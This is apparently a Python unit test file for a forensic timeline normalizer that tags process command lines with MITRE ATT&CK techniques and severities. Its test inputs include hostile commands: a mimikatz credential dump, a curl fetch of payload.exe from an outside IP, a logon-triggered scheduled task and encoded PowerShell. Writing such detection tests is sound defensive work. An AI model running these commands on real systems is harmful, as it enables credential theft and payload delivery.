"""
tests/unit/test_timeline_normalizer.py

Testa a heurística de tagging MITRE aplicada a processos na
normalização da timeline: comandos benignos não devem gerar
técnicas, comandos claramente suspeitos devem ser classificados
corretamente.
"""

from __future__ import annotations

from timeline.normalizer import classify_process


def test_benign_process_has_no_mitre_tags():
    mitre, severity = classify_process("bash", "/bin/bash -c ls -la")
    assert mitre == []
    assert severity == "low"


def test_encoded_powershell_is_high_severity_execution():
    mitre, severity = classify_process(
        "powershell.exe", "powershell.exe -EncodedCommand SQBFAFgA..."
    )
    assert "T1059.001" in mitre
    assert severity == "high"


def test_scheduled_task_creation_is_flagged_as_persistence():
    mitre, severity = classify_process(
        "schtasks.exe", "schtasks /create /tn Updater /tr payload.exe /sc onlogon"
    )
    assert "T1053" in mitre
    assert severity == "medium"


def test_mimikatz_is_flagged_as_credential_access_high():
    mitre, severity = classify_process("mimikatz.exe", "mimikatz.exe sekurlsa::logonpasswords")
    assert "T1003" in mitre
    assert severity == "high"


def test_curl_to_external_url_is_flagged_as_ingress_tool_transfer():
    mitre, severity = classify_process("curl", "curl -o payload.exe http://192.0.2.10/payload.exe")
    assert "T1105" in mitre
